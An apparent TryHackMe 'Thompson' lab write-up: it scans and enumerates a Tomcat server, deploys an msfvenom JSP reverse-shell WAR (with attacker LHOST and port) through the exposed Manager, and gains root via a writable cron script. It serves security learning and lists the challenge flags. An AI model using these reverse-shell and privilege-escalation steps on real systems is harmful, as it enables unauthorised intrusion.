
 Thompson - TryHackMe

## Scanning

nmap -sS -n -Pn 10.114.130.50 -sV
Found:

22/tcp - SSH - OpenSSH 7.2p2 Ubuntu
8009/tcp - ajp13 - Apache Jserv
8080/tcp - http - Apache Tomcat 8.5.5


## Enumeration
Gobuster on Tomcat:

/docs T
/examples
/host-manager
/manager
Tomcat Manager was accessible.

## Initial Access
Created JSP reverse shell as WAR:

Bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.154.142 LPORT=4477 -f war > shell.war
Uploaded shell.war via Tomcat Manager -> Deploy WAR file to deploy.

Got shell as user tomcat, then moved to user jack.

User flag in /home/jack/user.txt:

39400c90bc683a41a8935e4719f181bf

## Privilege Escalation
Checked cron:

Bash
cat /etc/crontab
Found:

Code
* * * * * root cd /home/jack && bash id.sh
id.sh is writable and executed every minute as root.

Proof file was created as root:

Code
-rw-r--r-- 1 root root 39 Dec 8 16:22 test.txt
Put reverse shell in id.sh, started listener on 6669, waited for cron to trigger.

Root Access
Bash
whoami
root

id
uid=0(root) gid=0(root) groups=0(root)
Root flag:
d89d5391984c0450a95497153ae7ca3a


What was found
Tomcat 8.5.5 with Manager accessible, allowed WAR deployment.
Cron job runs id.sh as root every minute, file was writable.
Misconfiguration allowed full compromise from Tomcat to root.

## Risk
Weak Tomcat deployment + insecure cron job = root access.
